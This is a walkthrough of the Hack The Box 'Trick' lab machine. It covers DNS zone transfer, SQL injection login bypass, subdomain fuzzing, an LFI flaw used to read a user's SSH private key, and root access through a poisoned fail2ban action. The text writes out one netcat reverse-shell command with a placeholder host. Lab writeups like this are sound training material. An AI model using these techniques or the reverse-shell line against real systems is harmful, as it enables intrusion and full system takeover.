Hack the box's Trick is a short exploration of how different enumeration techniques must be combined to achieve exploitation. 

To start with we scan the box with nmap, my current preferred methods are -sC -sV -O. I usually start by scanning the default 1000 ports to get started relatively quickly, though you can use -F if you'd like to go faster. Once I've got a few options to work with freely I start a full scan to account for the ports I've missed. 

The raw results of the initial scan are as follows:
![image](https://user-images.githubusercontent.com/22461604/196046132-6bca90b4-67bc-40f1-8c9e-72a915b91984.png)

Always be sure to save your nmap results to a file. 

In our scan we see several ports of interest. SMTP, DNS, and of course, HTTP. Nmap has already done some of the enumeration for us thanks to the -sC(defualt scripts command. Let's go through the ports in order. 

![image](https://user-images.githubusercontent.com/22461604/196046247-c9bc7f77-5f6b-481b-ad31-f06b38a0ffe4.png)
SMTP (mail service) has had several commands enumerated. The most interesting command here is the VRFY command, which can be used to enumerate users on a service using automated scripts. Unfortunately I did not end up using any of them in this test. 

![image](https://user-images.githubusercontent.com/22461604/196046310-b15c74fa-e67b-4c68-b9f1-709f66994366.png)

Public facing TCP DNS ports are always a red flag. Usually this indicates a misconfiguration that might allow for a DNS Zone transfer from a remote host. A service that should normally only be allowable internally. 

Finally we have our web server

![image](https://user-images.githubusercontent.com/22461604/196046367-7456c144-ac97-435a-9fab-27a4622a604e.png)

The nginx version number is not immediately vulnerable to any known exploits, however a web server often has far more to offer than just the services running on it. 

I don't often get the chance to test DNS servers so that's where I started. I'd heard about the potential dangers of zone transfers and after maybe 40 minutes of research and trial/error I'd produced valuable results. 

Using dig, a tool available with kali linux, we can attempt a zone transfer. First I tried with no domain specified. 

![image](https://user-images.githubusercontent.com/22461604/196046529-4a6b52ac-cb52-4353-8728-7ddcc4b4448a.png)

The zone transfer is possible but without a domain it produces no subdomain results. On a whim I tried trick.htb, and this is my first criticism of this box. While a case could be made for me knowing the boxes domain name in a real engagement this feels a little too close to guesswork for my tastes. Regardless in a real life situation one could enumerate domains and subdomains with nslookup, or OSINT tools such as google dorking or Sublist3r. For a more in depth tutorial heavy on OSINT methods of subdomain information check out tryhackme's course on subdomain enumeration.

https://tryhackme.com/room/subdomainenumeration

One of the methods described within, domain fuzzing, will turn out to be instrumental later. 

Regardless using trick.htb as the domain returned all the results that we needed for now. 

![image](https://user-images.githubusercontent.com/22461604/196046891-10ff0c6a-b2e5-4385-854e-0658e98e7c4d.png)

root.trick.htb seems promising but it returns the same web page that the default domain offers (which we'll see in a moment). However preprod-payroll is a subdomain that we were unaware of.  

So, let's take a look at the webpages in question. 

![image](https://user-images.githubusercontent.com/22461604/196047041-9f70fa3a-0ed0-4376-8f1a-45217425a0a0.png)

Clearly a website under construction, I spent quite a bit of time enumerating this page before moving onto our other subdomain. 

![image](https://user-images.githubusercontent.com/22461604/196047092-ddafd3d1-7843-4f79-9bac-9ede66471387.png)

Several gobuster scans revealed no accessible content of interest. Additionally inspecting the source code revealed some information about the themes and tools it was using, however after a fair amount of research time none of them seemed to be vulnerable either

![image](https://user-images.githubusercontent.com/22461604/196047161-ab06d47d-10fc-4693-bc96-20a87608a6e2.png)

Finally the email prompt doesn't actually work, so no chance of it exfiltrating back end server information, nore is it vulnerable to any injection type attacks. All in all the main page seems to be a dead end. So we move on. 

![image](https://user-images.githubusercontent.com/22461604/196047273-389a2e7c-c464-4ba3-b400-f1ec0c0664f9.png)

preprod-payroll.trick.htb is Immediately more interesting through a penetration tester's lens, though it may seem strange to get excited about a login page. 

For me the very first thing I check on an under-construction login page like this one is for sql-type injection vulnerabilities. I also keep the debugger open in firefox to watch how the server responds to these types of queries. 

![image](https://user-images.githubusercontent.com/22461604/196047467-bddd37de-8f22-4753-ba8c-57096e8e40eb.png)

Usually they don't produce immediate direct results but the potential to extract unintended information through sql injection is high in a lot of modern web infrastructure. 

![image](https://user-images.githubusercontent.com/22461604/196047488-8bc47de6-f68e-483a-bbd8-a9c835d4145a.png)

But then again, sometimes the results are fairly obvious. However, maybe the ease at which I gained access should have been some kind of indicator to me that this was a red herring, because after much exploration including checking for RFI and any sort of file upload I came up with nothing, other than a username and password for the account I was already logged into (that did not work with ssh either). A rabbit hole, this box is starting to rub me the wrong way. 

![image](https://user-images.githubusercontent.com/22461604/196047692-1afeb262-1479-4768-964b-d75282690f41.png)


Regardless when you obtain credentials make sure you keep them safe and to let your client know of the possible data leak. 

So back to square one. It took a lot of time and research to figure out the actual method by which I was supposed to gain access. I spent almost a day trying to scan and extract information from SMTP (if at first you don't try with this service, it may be better to jut move on). And this is where the second piece of guesswork comes in that I very much disliked. 

It eventually occured to me if one subdomain exists, that there might be others that the zone transfer didn't release to me. 

![image](https://user-images.githubusercontent.com/22461604/196047829-cd54b65c-131c-4faa-941d-85cd2cde7876.png)

So I tried fuzzing (see brute forcing) both the "preprod" and "payroll" parts of the url. It was kind of a hail mary but it actually turned up results. 

![image](https://user-images.githubusercontent.com/22461604/196047919-be52f402-48e5-4415-a7e7-2feb2b6a88cf.png)

Here's the verbiage I used with wfuzz. As a side note this is an excellent, powerful, flexible tool that I highly recommend. Using it I tried a whole list of possible subdomains that I downloaded courtesy of seclists here on githib. Using these parameters (and a loooong list of possible subdomains) a tester can test hundreds of subdomains for a response until finally we get a return. 

 
![image](https://user-images.githubusercontent.com/22461604/196048009-e47cdc43-894f-4255-befc-03e6d4c729f1.png)

another page. 

![image](https://user-images.githubusercontent.com/22461604/196048089-f4a1c97f-330b-4fe4-9297-9ff1e802ad97.png)

And so we re-enumerate. Are there other sub pages, code vulnerabilities, version based wrapper vulnerabilities, injections etc. 

![image](https://user-images.githubusercontent.com/22461604/196048144-a21e142b-d1c2-44ce-a456-fce7e95bc5b5.png)

This is a huge red flag. It seems like this page is pulling files directly from the computer with no sanitization or securities. And sure enough after editing the URL like this

![image](https://user-images.githubusercontent.com/22461604/196048194-3d9aa613-6f55-4ed7-aa74-e57438f80b51.png)

we where able to get a return

![image](https://user-images.githubusercontent.com/22461604/196048209-19390b41-026f-4ac8-b695-7e8fbe42f8c0.png)

(Side note i'm still unsure as to why sometimes for LFI you need to use four .... periods. I get the backslashes)

So we can get any file on the victim computer. What text based file might be most valuable to us to get a shell? How about the users ssh private key?(in actuality it took me several minutes to think of this.)

![image](https://user-images.githubusercontent.com/22461604/196048413-37093e93-fdb1-4e97-9f2b-d471ad55e8e7.png)

![image](https://user-images.githubusercontent.com/22461604/196048421-200e2103-9daa-496d-a353-b378dae4c78d.png)

And that's bingo. I downloaded it with wget like so. 

![image](https://user-images.githubusercontent.com/22461604/196048441-96895df9-1d69-421a-bf29-82209fc488aa.png)

edited the permissions (chmod 600) and we were off to the races with a shell.

![image](https://user-images.githubusercontent.com/22461604/196048457-06862e04-9e19-4324-8397-699243e6a623.png)

So we're at the user level now. Privilege escalation on this box was much simpler than the infiltration stage. I think the third or forth command I ran in an attempt to escalate privileges was sudo -l. 

![image](https://user-images.githubusercontent.com/22461604/196048664-8a791f39-3d15-416f-b536-858a0f492fac.png)

And that seems like something interesting. 

Some google research later and there was an article about how you can exploit a configured fail2ban service. 

In essence this service dictates how an the ssh service handles various circumstances, including but not limited to, what happens when an external user tries to log in too many times. 

on a ban (which occurs when someone tries to ssh in with a bad password repeatedly) this file determines what actions are taken

![image](https://user-images.githubusercontent.com/22461604/196048980-a87372f2-acca-4ad9-a3df-88f6eca28cf3.png)

and if we inspect it

![image](https://user-images.githubusercontent.com/22461604/196048854-67cb40b9-f99b-4ca0-abbb-49b15496fc75.png)

We see that this command is run. Now it should be noted that we cannot edit this file directly, but because our user Michael is in the security group

![image](https://user-images.githubusercontent.com/22461604/196049027-905ed2f2-2fb5-4038-aeee-0eaaad02e03b.png)

He can copy and move this file. 

SO by copying it to our home directory, editing that command to a reverse shell command (for example /usr/bin/nc Ip.address.here.at port -e /usr/bin/bash), then removing or moving the original file, then quickly moving in your newly edited poisoned file, and then restarting the service you'll be able to use your new rule to spawn a root shell (as this service runs as root) by spamming the server with ssh requests to log in

![image](https://user-images.githubusercontent.com/22461604/196049311-64916c98-7b9b-41c5-84b0-313febe16989.png)

(remember there's no root password required to sudo this command)

![image](https://user-images.githubusercontent.com/22461604/196049360-19a566a9-1ed1-4f14-839e-a01ab309811a.png)

Just remember to set up your listener at whatever port you decided to edit into your file. I use 1123

![image](https://user-images.githubusercontent.com/22461604/196050264-6716f0c5-b04b-40aa-b15b-1614219fde84.png)


![image](https://user-images.githubusercontent.com/22461604/196050273-9f0f8433-d43b-45d2-8612-28e759e3592d.png)


The third issue I have with this box is that every minute or so this folder is wiped and replaced with fresh files via a cronjob which just seems to be an intentional attempt at being annoying. What system administrator would do that if they didn't know this vulnerability existed?

Regardless using this trick I was able to get root. I like that this box made you use all different kinds of enumeration to reach the eventual solution, I disliked the guesswork and deliberate attempts to sabotage you. All in all I give it a 2/5. 

![image](https://user-images.githubusercontent.com/22461604/196050283-4912ebf0-d444-4f5a-a8a3-ac7d53227c66.png)
